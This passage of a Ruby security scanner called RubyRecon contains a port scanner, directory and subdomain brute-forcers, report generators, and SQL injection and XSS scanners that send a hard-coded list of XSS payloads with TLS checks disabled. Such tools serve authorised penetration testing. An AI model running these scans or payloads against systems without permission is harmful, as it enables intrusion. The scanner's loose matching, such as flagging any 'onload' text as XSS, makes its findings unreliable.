          Console.print_good("MX Records: #{@results[:mx_records].join(', ')}")
        end
      rescue
      end
      
      # NS Records
      begin
        ns_records = Resolv::DNS.new.getresources(@target, Resolv::DNS::Resource::IN::NS)
        if ns_records.any?
          @results[:ns_records] = ns_records.map { |ns| ns.name.to_s }
          Console.print_good("NS Records: #{@results[:ns_records].join(', ')}")
        end
      rescue
      end
      
      # TXT Records (for SPF, DMARC, etc)
      begin
        txt_records = Resolv::DNS.new.getresources(@target, Resolv::DNS::Resource::IN::TXT)
        if txt_records.any?
          @results[:txt_records] = txt_records.map { |txt| txt.strings.join(' ') }
          Console.print_good("TXT Records found: #{@results[:txt_records].length}")
        end
      rescue
      end
      
    rescue => e
      Console.print_error("DNS resolution failed: #{e.message}")
      return nil
    end
    
    @results[:ip_address]
  end
  
  def port_scan(ports = CONFIG[:common_ports])
    Console.print_status("Starting port scan on #{@target}")
    Console.print_status("Scanning #{ports.length} ports")
    
    open_ports = []
    mutex = Mutex.new
    total = ports.length
    completed = 0
    
    ports.each_slice(CONFIG[:threads]) do |batch|
      threads = []
      
      batch.each do |port|
        threads << Thread.new do
          if port_open?(@target, port)
            service = identify_service(port)
            mutex.synchronize do
              open_ports << { port: port, service: service }
              Console.print_good("Port #{port}/tcp open - #{service}")
            end
          end
          mutex.synchronize { completed += 1 }
          Console.progress_bar(completed, total)
        end
      end
      
      threads.each(&:join)
    end
    
    Console.clear_line
    @results[:open_ports] = open_ports.sort_by { |p| p[:port] }
    Console.print_good("Found #{open_ports.length} open ports")
    open_ports
  end
  
  def port_open?(host, port)
    Timeout.timeout(CONFIG[:timeout]) do
      socket = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
      sockaddr = Socket.sockaddr_in(port, host)
      
      begin
        socket.connect(sockaddr)
        socket.close
        true
      rescue
        false
      end
    end
  rescue Timeout::Error, StandardError
    false
  end
  
  def identify_service(port)
    services = {
      21 => 'FTP',
      22 => 'SSH',
      23 => 'Telnet',
      25 => 'SMTP',
      53 => 'DNS',
      80 => 'HTTP',
      110 => 'POP3',
      111 => 'RPC',
      135 => 'MSRPC',
      139 => 'NetBIOS',
      143 => 'IMAP',
      443 => 'HTTPS',
      445 => 'SMB',
      993 => 'IMAPS',
      995 => 'POP3S',
      1723 => 'PPTP',
      3306 => 'MySQL',
      3389 => 'RDP',
      5900 => 'VNC',
      8080 => 'HTTP Proxy',
      8443 => 'HTTPS Alt',
      9000 => 'Hadoop',
      10000 => 'Webmin',
      27017 => 'MongoDB',
      28017 => 'MongoDB HTTP',
      50000 => 'DB2'
    }
    
    services[port] || "Unknown (#{port})"
  end
  
  def scan_services
    Console.print_status("Scanning services on open ports")
    
    @results[:open_ports].each do |port_info|
      port = port_info[:port]
      
      case port
      when 80, 443, 8080, 8443
        scan_http_service(port)
      when 21
        scan_ftp_service(port)
      when 22
        scan_ssh_service(port)
      when 25
        scan_smtp_service(port)
      when 445, 139
        scan_smb_service(port)
      when 3306, 5432
        scan_database_service(port)
      end
    end
  end
  
  def scan_http_service(port)
    protocol = port == 443 ? 'https' : 'http'
    url = "#{protocol}://#{@target}:#{port}"
    
    Console.print_status("Scanning HTTP service at #{url}")
    
    begin
      uri = URI.parse(url)
      http = Net::HTTP.new(uri.host, uri.port)
      http.use_ssl = (protocol == 'https')
      http.verify_mode = OpenSSL::SSL::VERIFY_NONE
      http.open_timeout = CONFIG[:timeout]
      http.read_timeout = CONFIG[:timeout]
      
      request = Net::HTTP::Get.new(uri)
      request['User-Agent'] = CONFIG[:user_agent]
      
      response = http.request(request)
      
      service_info = {
        status: response.code,
        headers: response.to_hash,
        server: response['server'],
        powered_by: response['x-powered-by'],
        title: extract_title(response.body),
        technologies: detect_technologies(response),
        security_headers: check_security_headers(response)
      }
      
      @results[:services][port] = service_info
      
      Console.print_good("HTTP #{response.code} - #{service_info[:server] || 'Unknown Server'}")
      
    rescue => e
      Console.print_warning("HTTP scan failed: #{e.message}")
    end
  end
  
  def extract_title(body)
    return unless body
    if match = body.match(/<title>(.*?)<\/title>/i)
      CGI.unescapeHTML(match[1].strip)
    end
  end
  
  def detect_technologies(response)
    tech = []
    
    server = response['server']
    tech << "Server: #{server}" if server
    
    powered_by = response['x-powered-by']
    tech << "Powered By: #{powered_by}" if powered_by
    
    body = response.body
    if body
      tech << "WordPress" if body.include?('wp-content') || body.include?('wp-includes')
      tech << "Joomla" if body.include?('joomla')
      tech << "Drupal" if body.include?('drupal')
      tech << "Apache" if server&.include?('Apache')
      tech << "Nginx" if server&.include?('nginx')
      tech << "IIS" if server&.include?('IIS')
      tech << "PHP" if body.include?('php') || powered_by&.include?('PHP')
      tech << "ASP.NET" if powered_by&.include?('ASP.NET')
    end
    
    tech.uniq
  end
  
  def check_security_headers(response)
    headers = response.to_hash
    security = {}
    
    security[:x_frame_options] = headers['x-frame-options'] ? 'Present' : 'Missing'
    security[:x_content_type_options] = headers['x-content-type-options'] ? 'Present' : 'Missing'
    security[:x_xss_protection] = headers['x-xss-protection'] ? 'Present' : 'Missing'
    security[:strict_transport_security] = headers['strict-transport-security'] ? 'Present' : 'Missing'
    security[:content_security_policy] = headers['content-security-policy'] ? 'Present' : 'Missing'
    
    security
  end
  
  def full_scan
    Console.print_status("Starting full network scan on #{@target}")
    
    resolve_dns
    port_scan
    scan_services if @results[:open_ports].any?
    
    @results
  end
end

# =====================================================================
# DIRECTORY BRUTEFORCER (TETAP SAMA)
# =====================================================================

class DirectoryBruteforcer
  def initialize(base_url)
    @base_url = base_url
    @found_directories = []
    @uri = URI.parse(base_url)
  end
  
  def bruteforce
    Console.print_status("Starting directory brute force on #{@base_url}")
    
    total = CONFIG[:directories].length
    found = 0
    
    CONFIG[:directories].each_slice(50) do |batch|
      threads = []
      
      batch.each_with_index do |dir, index|
        threads << Thread.new do
          if test_directory(dir)
            found += 1
          end
        end
      end
      
      threads.each(&:join)
    end
    
    if @found_directories.any?
      Console.print_good("Found #{@found_directories.length} directories")
    else
      Console.print_warning("No directories found")
    end
    
    @found_directories
  end
  
  def test_directory(dir)
    begin
      url = "#{@base_url}/#{dir}"
      uri = URI.parse(url)
      http = Net::HTTP.new(uri.host, uri.port)
      http.use_ssl = (@uri.scheme == 'https')
      http.verify_mode = OpenSSL::SSL::VERIFY_NONE
      http.open_timeout = 2
      http.read_timeout = 2
      
      request = Net::HTTP::Get.new(uri)
      request['User-Agent'] = CONFIG[:user_agent]
      
      response = http.request(request)
      
      if [200, 301, 302, 403].include?(response.code.to_i)
        @found_directories << {
          path: "/#{dir}",
          status: response.code,
          size: response.body.length,
          title: extract_title(response.body)
        }
        Console.print_good("Directory: #{dir} - #{response.code}")
        return true
      end
    rescue => e
      # Ignore errors
    end
    false
  end
  
  def extract_title(body)
    return unless body
    if match = body.match(/<title>(.*?)<\/title>/i)
      CGI.unescapeHTML(match[1].strip)
    end
  end
end

# =====================================================================
# SUBDOMAIN ENUMERATOR (DIPERBAIKI)
# =====================================================================

class SubdomainEnumerator
  def initialize(domain)
    @domain = domain
    @found_subdomains = []
  end
  
  def enumerate
    Console.print_status("Enumerating subdomains for #{@domain}")
    
    methods = [
      :bruteforce,
      :certificate_transparency
    ]
    
    methods.each do |method|
      Console.print_status("Using #{method} method...")
      begin
        results = send(method)
        @found_subdomains.concat(results).uniq!
      rescue => e
        Console.print_warning("#{method} failed: #{e.message}")
      end
    end
    
    Console.print_good("Found #{@found_subdomains.length} subdomains")
    @found_subdomains
  end
  
  def bruteforce
    found = []
    total = CONFIG[:subdomain_wordlist].length
    completed = 0
    
    CONFIG[:subdomain_wordlist].each_slice(100) do |batch|
      threads = []
      
      batch.each do |subdomain|
        threads << Thread.new do
          target = "#{subdomain}.#{@domain}"
          
          begin
            ip = Resolv.getaddress(target)
            found << target
            Console.print_good("Subdomain: #{target} → #{ip}")
          rescue Resolv::ResolvError
            # Subdomain doesn't exist
          rescue => e
            # Other errors
          end
          
          Thread.current[:completed] = true
        end
      end
      
      threads.each(&:join)
      completed += batch.length
      Console.progress_bar(completed, total)
    end
    
    Console.clear_line
    found
  end
  
  def certificate_transparency
    found = []
    
    api_url = "https://crt.sh/?q=%.#{@domain}&output=json"
    
    begin
      uri = URI.parse(api_url)
      response = Net::HTTP.get(uri)
      data = JSON.parse(response)
      
      data.each do |entry|
        if entry['name_value']
          names = entry['name_value'].split('\n')
          names.each do |name|
            name = name.strip.downcase
            if name.end_with?(".#{@domain}") && !@found_subdomains.include?(name)
              found << name
              Console.print_good("CT Log: #{name}")
            end
          end
        end
      end
    rescue => e
      Console.print_warning("CT logs failed: #{e.message}")
    end
    
    found
  end
  
  # Fixed methods that were missing
  def check_common
    found = []
    common_subs = ['www', 'mail', 'ftp', 'smtp', 'pop', 'imap', 'webmail', 'admin']
    
    common_subs.each do |sub|
      target = "#{sub}.#{@domain}"
      begin
        Resolv.getaddress(target)
        found << target
        Console.print_good("Common subdomain: #{target}")
      rescue Resolv::ResolvError
        # Not found
      end
    end
    
    found
  end
  
  def search_dns
    found = []
    # Try DNS queries for common record types
    begin
      dns = Resolv::DNS.new
      
      # Check for wildcard
      wildcard_test = "random#{SecureRandom.hex(8)}.#{@domain}"
      begin
        Resolv.getaddress(wildcard_test)
        Console.print_warning("Possible wildcard DNS detected")
      rescue Resolv::ResolvError
        # No wildcard
      end
      
    rescue => e
      Console.print_warning("DNS search failed: #{e.message}")
    end
    
    found
  end
end

# =====================================================================
# REPORT GENERATOR (TETAP SAMA)
# =====================================================================

class ReportGenerator
  def initialize(results, target, scan_type = 'full')
    @results = results
    @target = target
    @scan_type = scan_type
    @timestamp = Time.now.strftime("%Y%m%d_%H%M%S")
    @output_dir = CONFIG[:output_dir]
    
    FileUtils.mkdir_p(@output_dir)
  end
  
  def generate_all
    Console.print_status("Generating reports...")
    
    generate_html_report
    generate_json_report
    generate_text_report
    
    Console.print_good("Reports saved to #{@output_dir}/")
  end
  
  def generate_html_report
    filename = "#{@output_dir}/report_#{@target.gsub(/[^\w]/, '_')}_#{@timestamp}.html"
    
    html = HTMLTemplate.generate_header("Security Assessment Report - #{@target}")
    
    html << generate_meta_info
    html << generate_summary_section
    html << generate_network_section if @results[:network]
    html << generate_vulnerabilities_section if @results[:web_vulns] && !@results[:web_vulns].empty?
    html << generate_subdomains_section if @results[:subdomains] && !@results[:subdomains].empty?
    html << generate_directories_section if @results[:directories] && !@results[:directories].empty?
    html << generate_recommendations
    html << HTMLTemplate.generate_footer
    
    File.write(filename, html)
    Console.print_good("HTML report saved: #{filename}")
  end
  
  def generate_meta_info
    <<~HTML
    <div class="meta-info">
        <div class="meta-item">
            <span class="meta-label">Target</span>
            <span class="meta-value">#{@target}</span>
        </div>
        <div class="meta-item">
            <span class="meta-label">Scan Date</span>
            <span class="meta-value">#{Time.now.strftime("%Y-%m-%d %H:%M:%S")}</span>
        </div>
        <div class="meta-item">
            <span class="meta-label">Scan Type</span>
            <span class="meta-value">#{@scan_type.capitalize}</span>
        </div>
        <div class="meta-item">
            <span class="meta-label">Report ID</span>
            <span class="meta-value">#{@timestamp}</span>
        </div>
    </div>
    <div class="content">
    HTML
  end
  
  def generate_summary_section
    critical = @results[:web_vulns]&.count { |v| v[:severity] == 'critical' } || 0
    high = @results[:web_vulns]&.count { |v| v[:severity] == 'high' } || 0
    medium = @results[:web_vulns]&.count { |v| v[:severity] == 'medium' } || 0
    low = @results[:web_vulns]&.count { |v| v[:severity] == 'low' } || 0
    
    open_ports = @results[:network]&.dig(:open_ports)&.length || 0
    subdomains = @results[:subdomains]&.length || 0
    directories = @results[:directories]&.length || 0
    
    html_content = <<~HTML
    <section id="executive-summary">
        <h2>📊 Executive Summary</h2>
        
        <div class="scan-summary">
            <h3>Scan Overview</h3>
            <p>Security assessment completed for <strong>#{@target}</strong>. Below is a summary of findings.</p>
            
            <div class="stats-grid">
                <div class="stat-item">
                    <div class="stat-value">#{critical + high + medium + low}</div>
                    <div class="stat-label">Total Findings</div>
                </div>
                <div class="stat-item">
                    <div class="stat-value">#{open_ports}</div>
                    <div class="stat-label">Open Ports</div>
                </div>
                <div class="stat-item">
                    <div class="stat-value">#{subdomains}</div>
                    <div class="stat-label">Subdomains</div>
                </div>
                <div class="stat-item">
                    <div class="stat-value">#{directories}</div>
                    <div class="stat-label">Directories</div>
                </div>
            </div>
        </div>
        
        <div class="summary-grid">
            <div class="summary-card critical">
                <h3>Critical</h3>
                <div class="summary-value">#{critical}</div>
                <p>Immediate action required</p>
            </div>
            <div class="summary-card high">
                <h3>High</h3>
                <div class="summary-value">#{high}</div>
                <p>Priority attention needed</p>
            </div>
            <div class="summary-card medium">
                <h3>Medium</h3>
                <div class="summary-value">#{medium}</div>
                <p>Should be addressed</p>
            </div>
            <div class="summary-card low">
                <h3>Low</h3>
                <div class="summary-value">#{low}</div>
                <p>Consider addressing</p>
            </div>
        </div>
        
        #{HTMLTemplate.generate_risk_assessment(critical, high, medium, low)}
    </section>
    HTML
    
    html_content
  end
  
  def generate_network_section
    network = @results[:network]
    return '' unless network
    
    ports_html = ''
    if network[:open_ports] && !network[:open_ports].empty?
      ports_html = '<table><tr><th>Port</th><th>Service</th><th>Status</th></tr>'
      network[:open_ports].each do |port_info|
        ports_html << "<tr><td>#{port_info[:port]}</td><td>#{port_info[:service]}</td><td class='port-open'>OPEN</td></tr>"
      end
      ports_html << '</table>'
    else
      ports_html = '<p>No open ports found.</p>'
    end
    
    <<~HTML
    <section id="network-findings">
        <h2>🌐 Network Discovery</h2>
        
        <h3>IP Address</h3>
        <p><strong>#{network[:ip_address] || 'Not resolved'}</strong></p>
        
        <h3>Open Ports</h3>
        #{ports_html}
        
        <h3>DNS Information</h3>
        <table>
            <tr><th>Record Type</th><th>Value</th></tr>
            <tr><td>Reverse DNS</td><td>#{network[:reverse_dns] || 'N/A'}</td></tr>
            <tr><td>MX Records</td><td>#{network[:mx_records]&.join('<br>') || 'N/A'}</td></tr>
            <tr><td>NS Records</td><td>#{network[:ns_records]&.join('<br>') || 'N/A'}</td></tr>
        </table>
    </section>
    HTML
  end
  
  def generate_vulnerabilities_section
    vulns = @results[:web_vulns] || []
    return '' if vulns.empty?
    
    vulns_html = ''
    
    vulns.each do |vuln|
      vulns_html << <<~HTML
      <div class="vuln-item #{vuln[:severity]}">
          <div class="vuln-header">
              <span class="vuln-type">#{vuln[:type].to_s.gsub('_', ' ').upcase}</span>
              <span class="vuln-severity severity-#{vuln[:severity]}">#{vuln[:severity].upcase}</span>
          </div>
          <div class="vuln-details">
              <div class="detail-item">
                  <span class="detail-label">Description:</span>
                  <span class="detail-value">#{vuln[:description]}</span>
              </div>
              <div class="detail-item">
                  <span class="detail-label">Location:</span>
                  <span class="detail-value"><code>#{vuln[:location]}</code></span>
              </div>
      HTML
      
      if vuln[:payload]
        vulns_html << <<~HTML
              <div class="detail-item">
                  <span class="detail-label">Payload:</span>
                  <span class="detail-value"><code>#{CGI.escapeHTML(vuln[:payload].to_s)}</code></span>
              </div>
        HTML
      end
      
      if vuln[:evidence]
        vulns_html << <<~HTML
              <div class="detail-item">
                  <span class="detail-label">Evidence:</span>
                  <span class="detail-value"><pre>#{CGI.escapeHTML(vuln[:evidence].to_s)}</pre></span>
              </div>
        HTML
      end
      
      vulns_html << '</div></div>'
    end
    
    <<~HTML
    <section id="vulnerabilities">
        <h2>⚠️ Vulnerability Findings</h2>
        <p>Total vulnerabilities found: <strong>#{vulns.length}</strong></p>
        
        <div class="vulnerability-list">
            #{vulns_html}
        </div>
    </section>
    HTML
  end
  
  def generate_subdomains_section
    subdomains = @results[:subdomains] || []
    return '' if subdomains.empty?
    
    subdomains_list = subdomains.map { |s| "<li>#{s}</li>" }.join
    
    <<~HTML
    <section id="subdomains">
        <h2>🌍 Subdomain Enumeration</h2>
        <p>Found <strong>#{subdomains.length}</strong> subdomains:</p>
        <ul>#{subdomains_list}</ul>
    </section>
    HTML
  end
  
  def generate_directories_section
    directories = @results[:directories] || []
    return '' if directories.empty?
    
    directories_list = directories.map { |d| "<li>#{d[:path]} - Status: #{d[:status]}#{d[:title] ? ', Title: ' + d[:title] : ''}</li>" }.join
    
    <<~HTML
    <section id="directories">
        <h2>📁 Directory Discovery</h2>
        <p>Found <strong>#{directories.length}</strong> accessible directories:</p>
        <ul>#{directories_list}</ul>
    </section>
    HTML
  end
  
  def generate_recommendations
    <<~HTML
    <section class="recommendations">
        <h2>🔧 Security Recommendations</h2>
        <p>Based on the scan results, consider the following actions:</p>
        <ul>
            <li>Address critical vulnerabilities immediately</li>
            <li>Implement proper input validation and output encoding</li>
            <li>Configure security headers (HSTS, CSP, X-Frame-Options)</li>
            <li>Regularly update software and dependencies</li>
            <li>Implement proper access controls and authentication</li>
            <li>Conduct regular security assessments</li>
            <li>Monitor logs for suspicious activities</li>
        </ul>
    </section>
    HTML
  end
  
  def generate_json_report
    filename = "#{@output_dir}/report_#{@target.gsub(/[^\w]/, '_')}_#{@timestamp}.json"
    
    report_data = {
      metadata: {
        target: @target,
        scan_type: @scan_type,
        timestamp: Time.now.iso8601,
        tool: 'RubyRecon v1.0'
      },
      results: @results
    }
    
    File.write(filename, JSON.pretty_generate(report_data))
    Console.print_good("JSON report saved: #{filename}")
  end
  
  def generate_text_report
    filename = "#{@output_dir}/report_#{@target.gsub(/[^\w]/, '_')}_#{@timestamp}.txt"
    
    text = []
    text << "=" * 80
    text << "RUBY RECON - SECURITY ASSESSMENT REPORT"
    text << "=" * 80
    text << "Target: #{@target}"
    text << "Scan Date: #{Time.now.strftime("%Y-%m-%d %H:%M:%S")}"
    text << "Scan Type: #{@scan_type}"
    text << ""
    
    if @results[:network]
      text << "NETWORK FINDINGS:"
      text << "IP Address: #{@results[:network][:ip_address] || 'N/A'}"
      text << ""
      
      if @results[:network][:open_ports] && !@results[:network][:open_ports].empty?
        text << "OPEN PORTS:"
        @results[:network][:open_ports].each do |port|
          text << "  #{port[:port]}/tcp - #{port[:service]}"
        end
        text << ""
      end
    end
    
    if @results[:subdomains] && !@results[:subdomains].empty?
      text << "SUBDOMAINS FOUND (#{@results[:subdomains].length}):"
      @results[:subdomains].each do |subdomain|
        text << "  • #{subdomain}"
      end
      text << ""
    end
    
    if @results[:directories] && !@results[:directories].empty?
      text << "DIRECTORIES FOUND (#{@results[:directories].length}):"
      @results[:directories].each do |dir|
        text << "  • #{dir[:path]} - Status: #{dir[:status]}, Size: #{dir[:size]} bytes"
      end
      text << ""
    end
    
    if @results[:web_vulns] && !@results[:web_vulns].empty?
      text << "VULNERABILITIES FOUND (#{@results[:web_vulns].length}):"
      text << ""
      
      @results[:web_vulns].each do |vuln|
        text << "[#{vuln[:severity].upcase}] #{vuln[:type].to_s.upcase}"
        text << "  Description: #{vuln[:description]}"
        text << "  Location: #{vuln[:location]}"
        text << "  Payload: #{vuln[:payload]}" if vuln[:payload]
        text << "  Evidence: #{vuln[:evidence]}" if vuln[:evidence]
        text << ""
      end
    end
    
    text << "END OF REPORT"
    text << "=" * 80
    
    File.write(filename, text.join("\n"))
    Console.print_good("Text report saved: #{filename}")
  end
end

# =====================================================================
# ENHANCED SQL INJECTION SCANNER (TERPISAH)
# =====================================================================

class SQLInjectionScanner
  def initialize(base_url)
    @base_url = base_url
    @vulnerabilities = []
    @tested_params = 0
    @found_vulns = 0
  end
  
  def scan
    Console.print_header("SQL INJECTION SCANNER")
    Console.print_status("Starting SQL Injection scan on #{@base_url}")
    
    # Extract all URLs and parameters
    urls_to_test = discover_urls_with_params
    
    if urls_to_test.empty?
      Console.print_warning("No URLs with parameters found to test")
      return @vulnerabilities
    end
    
    Console.print_info("Found #{urls_to_test.length} URLs with parameters to test")
    
    urls_to_test.each_with_index do |url_info, index|
      Console.print_status("Testing URL #{index + 1}/#{urls_to_test.length}: #{url_info[:url]}")
      test_url_for_sql(url_info)
    end
    
    if @found_vulns > 0
      Console.print_success("Found #{@found_vulns} SQL Injection vulnerabilities! 🔴")
    else
      Console.print_good("No SQL Injection vulnerabilities found 🟢")
    end
    
    @vulnerabilities
  end
  
  def discover_urls_with_params
    urls = []
    
    # First, try to get the main page and extract links
    main_response = fetch_url(@base_url)
    return urls unless main_response
    
    # Extract links from HTML
    links = extract_links(main_response.body)
    
    # Filter links with parameters
    links.each do |link|
      if link.include?('?')
        # Make absolute URL
        absolute_url = make_absolute_url(link, @base_url)
        if absolute_url && absolute_url.start_with?('http')
          uri = URI.parse(absolute_url)
          params = CGI.parse(uri.query) if uri.query
          
          if params && !params.empty?
            urls << {
              url: absolute_url,
              params: params
            }
          end
        end
      end
    end
    
    # Also test common parameter patterns
    common_endpoints = [
      'index.php?id=1',
      'page.php?id=1',
      'article.php?id=1',
      'product.php?id=1',
      'user.php?id=1',
      'profile.php?id=1',
      'category.php?id=1',
      'view.php?id=1',
      'details.php?id=1',
      'item.php?id=1'
    ]
    
    common_endpoints.each do |endpoint|
      url = "#{@base_url}/#{endpoint}"
      urls << {
        url: url,
        params: CGI.parse('id=1')
      }
    end
    
    urls.uniq { |u| u[:url] }
  end
  
  def test_url_for_sql(url_info)
    url = url_info[:url]
    original_params = url_info[:params]
    
    original_params.each do |param_name, param_values|
      param_values.each do |original_value|
        CONFIG[:sql_payloads].each do |payload|
          @tested_params += 1
          
          # Create test URL with payload
          test_params = original_params.dup
          test_params[param_name] = [payload]
          
          test_url = build_url_with_params(url, test_params)
          
          Console.print_status("Testing param: #{param_name} = #{payload[0..30]}...") if @tested_params % 10 == 0
          
          response = fetch_url(test_url)
          
          if detect_sql_injection(response, payload)
            @found_vulns += 1
            @vulnerabilities << {
              type: 'sql_injection',
              severity: 'critical',
              description: "SQL Injection vulnerability detected in parameter: #{param_name}",
              location: test_url,
              payload: payload,
              evidence: extract_error_message(response.body),
              recommendation: "Implement parameterized queries, input validation, and use prepared statements"
            }
            
            Console.print_critical("SQL Injection FOUND! Parameter: #{param_name}, URL: #{test_url}")
            Console.print_failure("Payload: #{payload}")
            return true
          end
        end
      end
    end
    
    false
  end
  
  def detect_sql_injection(response, payload)
    # SQL error patterns
    sql_error_patterns = [
      /sql syntax.*mysql/i,
      /warning.*mysql/i,
      /unclosed quotation mark/i,
      /you have an error in your sql syntax/i,
      /mysql_fetch_array/,
      /mysql_fetch_assoc/,
      /mysql_fetch_row/,
      /mysql_num_rows/,
      /odbc microsoft access driver/i,
      /microsoft ole db provider/i,
      /incorrect syntax near/i,
      /syntax error.*sql/i,
      /postgresql.*error/i,
      /ora-[0-9]/i,
      /pls-[0-9]/i,
      /sqlite.*error/i,
      /mysql.*error/i,
      /postgres.*error/i,
      /mssql.*error/i,
      /database.*error/i,
      /division by zero/i
    ]
    
    # Check for SQL error patterns
    sql_error_patterns.each do |pattern|
      return true if response.body =~ pattern
    end
    
    # Check for time-based delays (basic)
    if response.code.to_i >= 500 && response.body.include?('database')
      return true
    end
    
    # Check for different content length or error responses
    original_response = fetch_url(@base_url)
    if original_response && response.body.length < original_response.body.length * 0.5
      # Significant content reduction might indicate error
      if response.body.include?('error') || response.body.include?('SQL')
        return true
      end
    end
    
    false
  end
  
  def build_url_with_params(base_url, params)
    uri = URI.parse(base_url)
    query_string = params.map { |k, v| "#{k}=#{CGI.escape(v.first.to_s)}" }.join('&')
    "#{uri.scheme}://#{uri.host}#{uri.port == 80 ? '' : ":#{uri.port}"}#{uri.path}?#{query_string}"
  end
  
  def extract_links(html)
    links = []
    
    # Simple regex for href attributes
    html.scan(/href=["']([^"']+)["']/i) do |match|
      links << match[0]
    end
    
    html.scan(/src=["']([^"']+)["']/i) do |match|
      links << match[0]
    end
    
    links.uniq
  end
  
  def make_absolute_url(relative_url, base_url)
    return relative_url if relative_url.start_with?('http')
    
    begin
      base_uri = URI.parse(base_url)
      
      if relative_url.start_with?('/')
        "#{base_uri.scheme}://#{base_uri.host}#{relative_url}"
      else
        "#{base_uri.scheme}://#{base_uri.host}/#{relative_url}"
      end
    rescue
      nil
    end
  end
  
  def extract_error_message(html)
    error_patterns = [
      /<div[^>]*class=["'][^"']*error["'][^>]*>(.*?)<\/div>/im,
      /<span[^>]*class=["'][^"']*error["'][^>]*>(.*?)<\/span>/im,
      /<p[^>]*class=["'][^"']*error["'][^>]*>(.*?)<\/p>/im,
      /Error:(.*?)</im,
      /Warning:(.*?)</im,
      /SQL.*Error:(.*?)</im
    ]
    
    error_patterns.each do |pattern|
      match = html.match(pattern)
      return match[1].strip if match && match[1]
    end
    
    # Return first 200 chars if no pattern matches
    html[0..200].gsub(/\s+/, ' ').strip
  end
  
  def fetch_url(url)
    begin
      uri = URI.parse(url)
      
      http = Net::HTTP.new(uri.host, uri.port)
      http.use_ssl = (uri.scheme == 'https')
      http.verify_mode = OpenSSL::SSL::VERIFY_NONE
      http.open_timeout = CONFIG[:timeout]
      http.read_timeout = CONFIG[:timeout]
      
      request = Net::HTTP::Get.new(uri)
      request['User-Agent'] = CONFIG[:user_agent]
      
      response = http.request(request)
      response
    rescue => e
      Console.print_warning("Failed to fetch #{url}: #{e.message}")
      nil
    end
  end
end

# =====================================================================
# ENHANCED XSS SCANNER (TERPISAH)
# =====================================================================

class XSSScanner
  def initialize(base_url)
    @base_url = base_url
    @vulnerabilities = []
    @tested_params = 0
    @found_vulns = 0
  end
  
  def scan
    Console.print_header("XSS (CROSS-SITE SCRIPTING) SCANNER")
    Console.print_status("Starting XSS scan on #{@base_url}")
    
    # Extract all URLs and parameters
    urls_to_test = discover_urls_with_params
    
    if urls_to_test.empty?
      Console.print_warning("No URLs with parameters found to test")
      return @vulnerabilities
    end
    
    Console.print_info("Found #{urls_to_test.length} URLs with parameters to test")
    
    urls_to_test.each_with_index do |url_info, index|
      Console.print_status("Testing URL #{index + 1}/#{urls_to_test.length}: #{url_info[:url]}")
      test_url_for_xss(url_info)
    end
    
    if @found_vulns > 0
      Console.print_success("Found #{@found_vulns} XSS vulnerabilities! 🔴")
    else
      Console.print_good("No XSS vulnerabilities found 🟢")
    end
    
    @vulnerabilities
  end
  
  def discover_urls_with_params
    urls = []
    
    # Try to get the main page and extract links
    main_response = fetch_url(@base_url)
    return urls unless main_response
    
    # Extract links from HTML
    links = extract_links(main_response.body)
    
    # Filter links with parameters (likely search, filter, etc.)
    links.each do |link|
      if link.include?('?')
        # Common XSS parameters
        if link =~ /[?&](q|query|search|s|keyword|name|title)=/i
          absolute_url = make_absolute_url(link, @base_url)
          if absolute_url && absolute_url.start_with?('http')
            uri = URI.parse(absolute_url)
            params = CGI.parse(uri.query) if uri.query
            
            if params && !params.empty?
              urls << {
                url: absolute_url,
                params: params
              }
            end
          end
        end
      end
    end
    
    # Test common XSS endpoints
    common_xss_endpoints = [
      'search?q=test',
      'search.php?q=test',
      'search.aspx?q=test',
      'search.jsp?q=test',
      'find?q=test',
      'query?q=test',
      's?q=test',
      'q?q=test',
      'keyword?q=test',
      'filter?q=test',
      'comment?text=test',
      'review?text=test',
      'feedback?text=test',
      'contact?message=test',
      'support?message=test'
    ]
    
    common_xss_endpoints.each do |endpoint|
      url = "#{@base_url}/#{endpoint}"
      param_name = endpoint.split('?').last.split('=').first
      urls << {
        url: url,
        params: { param_name => ['test'] }
      }
    end
    
    urls.uniq { |u| u[:url] }
  end
  
  def test_url_for_xss(url_info)
    url = url_info[:url]
    original_params = url_info[:params]
    
    original_params.each do |param_name, param_values|
      param_values.each do |original_value|
        # Use XSS payloads specifically
        xss_payloads = [
          "<script>alert('XSS')</script>",
          "\"><script>alert('XSS')</script>",
          "'><script>alert('XSS')</script>",
          "<img src=x onerror=alert('XSS')>",
          "<svg onload=alert('XSS')>",
          "javascript:alert('XSS')",
          "\" onmouseover=\"alert('XSS')"
        ]
        
        xss_payloads.each do |payload|
          @tested_params += 1
          
          # Create test URL with XSS payload
          test_params = original_params.dup
          test_params[param_name] = [payload]
          
          test_url = build_url_with_params(url, test_params)
          
          Console.print_status("Testing XSS param: #{param_name}") if @tested_params % 10 == 0
          
          response = fetch_url(test_url)
          
          if detect_xss(response, payload)
            @found_vulns += 1
            severity = determine_xss_severity(response, payload)
            
            @vulnerabilities << {
              type: 'xss',
              severity: severity,
              description: "#{severity.capitalize} severity XSS vulnerability in parameter: #{param_name}",
              location: test_url,
              payload: payload,
              evidence: "Payload reflected in response body",
              recommendation: "Implement proper output encoding, Content Security Policy (CSP), and input validation"
            }
            
            Console.print_critical("XSS FOUND! Parameter: #{param_name}, URL: #{test_url}")
            Console.print_failure("Payload: #{payload}")
            Console.print_warning("Severity: #{severity.upcase}")
            return true
          end
        end
      end
    end
    
    false
  end
  
  def detect_xss(response, payload)
    return false unless response
    
    # Check if payload is directly reflected
    return true if response.body.include?(payload)
    
    # Check for encoded payloads
    html_encoded = payload.gsub('<', '&lt;').gsub('>', '&gt;').gsub('"', '&quot;').gsub("'", '&#39;')
    return true if response.body.include?(html_encoded)
    
    # Check for partial reflection (script tags)
    if payload.include?('<script>')
      # Look for script tag reflection even if encoded
      return true if response.body.include?('script') && response.body.include?('alert')
    end
    
    # Check for event handlers
    if payload.include?('onerror') || payload.include?('onload') || payload.include?('onmouseover')
      return true if response.body.include?('onerror') || response.body.include?('onload') || response.body.include?('onmouseover')
    end
    
    false
  end
  
  def determine_xss_severity(response, payload)
    # Determine severity based on payload type and reflection
    if payload.include?('<script>') && response.body.include?(payload)
      'critical'
    elsif payload.include?('onerror') || payload.include?('onload')
      'high'
    elsif payload.include?('javascript:')
      'medium'
    else
      'low'
    end
  end
  
  def build_url_with_params(base_url, params)
    uri = URI.parse(base_url)
    query_string = params.map { |k, v| "#{k}=#{CGI.escape(v.first.to_s)}" }.join('&')
    "#{uri.scheme}://#{uri.host}#{uri.port == 80 ? '' : ":#{uri.port}"}#{uri.path}?#{query_string}"
  end
  
  def extract_links(html)
    links = []
    
